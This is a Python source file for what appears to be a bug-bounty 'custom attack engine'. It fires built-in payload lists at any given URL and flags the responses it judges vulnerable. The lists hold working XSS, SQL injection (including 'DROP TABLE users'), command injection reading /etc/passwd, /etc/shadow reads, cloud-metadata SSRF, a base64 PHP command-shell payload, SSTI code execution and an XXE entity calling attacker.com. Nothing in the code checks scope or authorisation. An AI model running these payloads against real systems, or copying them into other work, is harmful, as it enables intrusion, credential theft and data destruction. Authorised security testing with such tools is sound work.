"""
Bug Bounty Agent - Custom Attack Engine
Precision strikes on specific URLs with customizable payloads and attack types.
"""

import os as _os, sys as _sys
_os.environ.setdefault("PYTHONUTF8", "1")
if _sys.platform == "win32":
    try:
        _sys.stdout.reconfigure(encoding="utf-8", errors="replace")
        _sys.stderr.reconfigure(encoding="utf-8", errors="replace")
    except Exception:
        pass

import asyncio
import json
import logging
import re
import time
import urllib.parse
from pathlib import Path
from typing import Optional, List, Dict

import httpx

from config import REQUEST_TIMEOUT, USER_AGENTS, MAX_CONCURRENT

logger = logging.getLogger(__name__)

# ═══════════════════════════════════════════════════════════════════
# ATTACK PAYLOADS BY TYPE
# ═══════════════════════════════════════════════════════════════════

ATTACK_PAYLOADS = {
    "xss": [
        "<script>alert(1)</script>",
        "<img src=x onerror=alert(1)>",
        "\"><script>alert(1)</script>",
        "'><script>alert(1)</script>",
        "<svg/onload=alert(1)>",
        "{{constructor.constructor('alert(1)')()}}",
        "${7*7}",
        "<iframe src='javascript:alert(1)'>",
    ],
    "sqli": [
        "'",
        "''",
        "' OR '1'='1",
        "' OR 1=1--",
        "' UNION SELECT NULL--",
        "'; DROP TABLE users--",
        "1; WAITFOR DELAY '0:0:5'--",
        "admin'--",
        "1 OR 1=1",
        "' AND 1=CONVERT(int,(SELECT TOP 1 table_name FROM information_schema.tables))--",
    ],
    "lfi": [
        "../../../etc/passwd",
        "....//....//....//etc/passwd",
        "/etc/passwd",
        "/etc/shadow",
        "C:\\Windows\\System32\\drivers\\etc\\hosts",
        "php://filter/convert.base64-encode/resource=index.php",
        "file:///etc/passwd",
        "data://text/plain;base64,PD9waHAgc3lzdSgkX0dFVFsnY21kJ10pOyA/Pg==",
    ],
    "rce": [
        "; id",
        "| id",
        "`id`",
        "$(id)",
        "; whoami",
        "| cat /etc/passwd",
        "; cat /etc/passwd",
        "&& ping -c 4 127.0.0.1",
        "; sleep 5",
        "| sleep 5",
    ],
    "ssrf": [
        "http://169.254.169.254/latest/meta-data/",
        "http://127.0.0.1:22",
        "http://localhost:8080",
        "file:///etc/passwd",
        "dict://127.0.0.1:11211/",
        "gopher://127.0.0.1:6379/_INFO",
        "http://[::]:80/",
        "http://0.0.0.0:22",
    ],
    "idor": [
        "0",
        "-1",
        "999999",
        "1e308",
        "%00",
        "null",
        "undefined",
        "..",
        "/",
    ],
    "ssti": [
        "{{7*7}}",
        "{{7*'7'}}",
        "${7*7}",
        "#{7*7}",
        "{{config}}",
        "{{self._app_ctx_object.__class__.__mro__[2].__subclasses__()}}",
        "<%= 7 * 7 %>",
        "${T(java.lang.Runtime).getRuntime().exec('id')}",
    ],
    "xxe": [
        '<!DOCTYPE foo [<!ENTITY xxe SYSTEM "file:///etc/passwd">]><foo>&xxe;</foo>',
        '<!DOCTYPE foo [<!ENTITY xxe SYSTEM "http://attacker.com">]><foo>&xxe;</foo>',
    ],
}

# Common fuzzing patterns
FUZZ_MARKERS = ["FUZZ", "__FUZZ__", "{{FUZZ}}", "<FUZZ>", "{FUZZ}", "%FUZZ%", "$FUZZ$"]


class CustomAttacker:
    """Precision attack engine for targeted vulnerability testing."""
    
    def __init__(
        self,
        target_url: str,
        attack_types: List[str] = None,
        rps: float = 2.0,
        custom_payloads: List[str] = None,
        headers: Dict[str, str] = None,
        cookies: Dict[str, str] = None,
        timeout: int = 10,
        follow_redirects: bool = True,
    ):
        self.target_url = target_url
        self.attack_types = attack_types or ["all"]
        self.rps = rps
        self.delay = 1.0 / rps if rps > 0 else 0
        self.custom_payloads = custom_payloads or []
        self.headers = headers or {}
        self.cookies = cookies or {}
        self.timeout = timeout
        self.follow_redirects = follow_redirects
        
        self.results = {
            "target": target_url,
            "attack_types": self.attack_types,
            "rps": rps,
            "total_requests": 0,
            "findings": [],
            "errors": [],
            "stats": {
                "xss_tests": 0,
                "sqli_tests": 0,
                "lfi_tests": 0,
                "rce_tests": 0,
                "ssrf_tests": 0,
                "idor_tests": 0,
                "ssti_tests": 0,
                "xxe_tests": 0,
            }
        }
        
        # Default headers
        self.default_headers = {
            "User-Agent": USER_AGENTS[0],
            "Accept": "*/*",
            "Accept-Language": "en-US,en;q=0.9",
        }
        self.default_headers.update(self.headers)
    
    def _get_payloads(self, attack_type: str) -> List[str]:
        """Get payloads for specific attack type."""
        if attack_type == "all":
            all_payloads = []
            for payloads in ATTACK_PAYLOADS.values():
                all_payloads.extend(payloads)
            return all_payloads + self.custom_payloads
        
        payloads = ATTACK_PAYLOADS.get(attack_type, [])
        return payloads + self.custom_payloads
    
    def _detect_fuzz_position(self) -> tuple:
        """Detect where FUZZ marker is in URL (param value, path, etc.)."""
        url = self.target_url
        
        # Check for markers in URL
        for marker in FUZZ_MARKERS:
            if marker in url:
                return ("marker", marker)
        
        # Check if there are query parameters
        if "?" in url:
            return ("param_value", None)
        
        # Default: append to path
        return ("path", None)
    
    def _build_test_urls(self, payload: str, position: tuple) -> List[str]:
        """Build test URLs based on fuzz position."""
        pos_type, marker = position
        urls = []
        
        if pos_type == "marker":
            # Replace marker with payload
            urls.append(self.target_url.replace(marker, urllib.parse.quote(payload)))
        
        elif pos_type == "param_value":
            # Add payload as new parameter or replace existing
            separator = "&" if "?" in self.target_url else "?"
            urls.append(f"{self.target_url}{separator}test={urllib.parse.quote(payload)}")
        
        elif pos_type == "path":
            # Append to path
            urls.append(f"{self.target_url.rstrip('/')}/{urllib.parse.quote(payload)}")
        
        return urls
    
    async def _test_payload(
        self,
        client: httpx.AsyncClient,
        payload: str,
        attack_type: str,
        position: tuple
    ) -> Optional[Dict]:
        """Test single payload and check for vulnerabilities."""
        await asyncio.sleep(self.delay)  # Rate limiting
        
        test_urls = self._build_test_urls(payload, position)
        
        for test_url in test_urls:
            try:
                self.results["total_requests"] += 1
                
                start_time = time.time()
                response = await client.get(
                    test_url,
                    headers=self.default_headers,
                    cookies=self.cookies,
                    follow_redirects=self.follow_redirects,
                    timeout=self.timeout,
                )
                response_time = time.time() - start_time
                
                body = response.text
                status = response.status_code
                
                # Check for vulnerabilities
                finding = self._analyze_response(
                    payload, attack_type, body, status, response_time, test_url
                )
                
                if finding:
                    return finding
                
            except httpx.RequestError as e:
                self.results["errors"].append({
                    "url": test_url,
                    "error": str(e),
                    "payload": payload,
                })
            except Exception as e:
                logger.error(f"Unexpected error: {e}")
        
        return None
    
    def _analyze_response(
        self,
        payload: str,
        attack_type: str,
        body: str,
        status: int,
        response_time: float,
        url: str
    ) -> Optional[Dict]:
        """Analyze response for vulnerability indicators."""
        finding = None
        
        # XSS detection
        if attack_type in ["xss", "all"]:
            if payload in body or payload.replace(" ", "") in body.replace(" ", ""):
                # Check if it's reflected without proper encoding
                if "<script>" in body or "onerror=" in body or "onload=" in body:
                    finding = {
                        "type": "XSS",
                        "severity": "high",
                        "url": url,
                        "payload": payload,
                        "evidence": "Payload reflected in response",
                        "status": status,
                        "response_time": response_time,
                    }
        
        # SQLi detection
        if attack_type in ["sqli", "all"] and not finding:
            sql_errors = [
                "sql syntax", "mysql", "postgresql", "oracle", "sqlite",
                "syntax error", "ORA-", "SQLServer", "ODBC", "JDBC"
            ]
            body_lower = body.lower()
            for err in sql_errors:
                if err in body_lower:
                    finding = {
                        "type": "SQL Injection",
                        "severity": "critical",
                        "url": url,
                        "payload": payload,
                        "evidence": f"SQL error detected: {err}",
                        "status": status,
                        "response_time": response_time,
                    }
                    break
            
            # Time-based detection
            if response_time > 5 and ("sleep" in payload or "waitfor" in payload or "delay" in payload):
                finding = {
                    "type": "Time-Based SQL Injection",
                    "severity": "critical",
                    "url": url,
                    "payload": payload,
                    "evidence": f"Delayed response ({response_time:.2f}s) suggests time-based injection",
                    "status": status,
                    "response_time": response_time,
                }
        
        # LFI detection
        if attack_type in ["lfi", "all"] and not finding:
            if "root:" in body and "/bin/" in body:
                finding = {
                    "type": "Local File Inclusion",
                    "severity": "critical",
                    "url": url,
                    "payload": payload,
                    "evidence": "/etc/passwd content detected",
                    "status": status,
                    "response_time": response_time,
                }
        
        # SSTI detection
        if attack_type in ["ssti", "all"] and not finding:
            if "49" in body and ("{{7*7}}" in payload or "${7*7}" in payload):
                finding = {
                    "type": "Server-Side Template Injection",
                    "severity": "critical",
                    "url": url,
                    "payload": payload,
                    "evidence": "Template expression evaluated (7*7=49)",
                    "status": status,
                    "response_time": response_time,
                }
        
        # SSRF detection (basic)
        if attack_type in ["ssrf", "all"] and not finding:
            if "meta-data" in body.lower() or "ami-id" in body.lower():
                finding = {
                    "type": "Server-Side Request Forgery",
                    "severity": "critical",
                    "url": url,
                    "payload": payload,
                    "evidence": "AWS metadata endpoint accessed",
                    "status": status,
                    "response_time": response_time,
                }
        
        # Update stats
        stat_key = f"{attack_type}_tests"
        if stat_key in self.results["stats"]:
            self.results["stats"][stat_key] += 1
        
        return finding
    
    async def run_attack(self) -> Dict:
        """Execute the attack campaign."""
        print(f"\n🎯 Starting custom attack on: {self.target_url}")
        print(f"   Attack types: {', '.join(self.attack_types)}")
        print(f"   RPS limit: {self.rps}")
        print(f"   Total payloads: {len(self._get_payloads('all')) if 'all' in self.attack_types else sum(len(self._get_payloads(t)) for t in self.attack_types)}\n")
        
        position = self._detect_fuzz_position()
        print(f"   Fuzz position: {position[0]}{' (' + position[1] + ')' if position[1] else ''}\n")
        
        async with httpx.AsyncClient(
            verify=False,
            timeout=self.timeout,
            follow_redirects=self.follow_redirects,
        ) as client:
            
            for attack_type in self.attack_types:
                payloads = self._get_payloads(attack_type)
                print(f"   Testing {attack_type.upper()} ({len(payloads)} payloads)...")
                
                for payload in payloads:
                    finding = await self._test_payload(client, payload, attack_type, position)
                    
                    if finding:
                        self.results["findings"].append(finding)
                        print(f"      ⚠️  POTENTIAL {finding['type'].upper()} FOUND!")
                        print(f"          Payload: {payload[:60]}...")
                        print(f"          Evidence: {finding['evidence']}")
        
        # Summary
        print(f"\n✅ Attack complete!")
        print(f"   Total requests: {self.results['total_requests']}")
        print(f"   Findings: {len(self.results['findings'])}")
        if self.results["errors"]:
            print(f"   Errors: {len(self.results['errors'])}")
        
        return self.results


async def custom_attack(
    target_url: str,
    attack_types: List[str] = None,
    rps: float = 2.0,
    custom_payloads_file: str = None,
    headers: Dict[str, str] = None,
    cookies: Dict[str, str] = None,
    timeout: int = 10,
) -> Dict:
    """
    Run custom attack on specific URL.
    
    Args:
        target_url: Target URL (can include FUZZ marker)
        attack_types: List of attack types (xss, sqli, lfi, rce, ssrf, idor, ssti, xxe, all)
        rps: Requests per second limit
        custom_payloads_file: Path to file with custom payloads
        headers: Custom headers
        cookies: Custom cookies
        timeout: Request timeout in seconds
    
    Returns:
        Dictionary with attack results
    """
    # Load custom payloads if provided
    custom_payloads = []
    if custom_payloads_file:
        try:
            payload_path = Path(custom_payloads_file)
            if payload_path.exists():
                custom_payloads = [
                    line.strip() 
                    for line in payload_path.read_text().splitlines() 
                    if line.strip() and not line.startswith("#")
                ]
                print(f"   Loaded {len(custom_payloads)} custom payloads from {custom_payloads_file}")
        except Exception as e:
            print(f"   ⚠️  Could not load payloads: {e}")
    
    attacker = CustomAttacker(
        target_url=target_url,
        attack_types=attack_types,
        rps=rps,
        custom_payloads=custom_payloads,
        headers=headers,
        cookies=cookies,
        timeout=timeout,
    )
    
    return await attacker.run_attack()
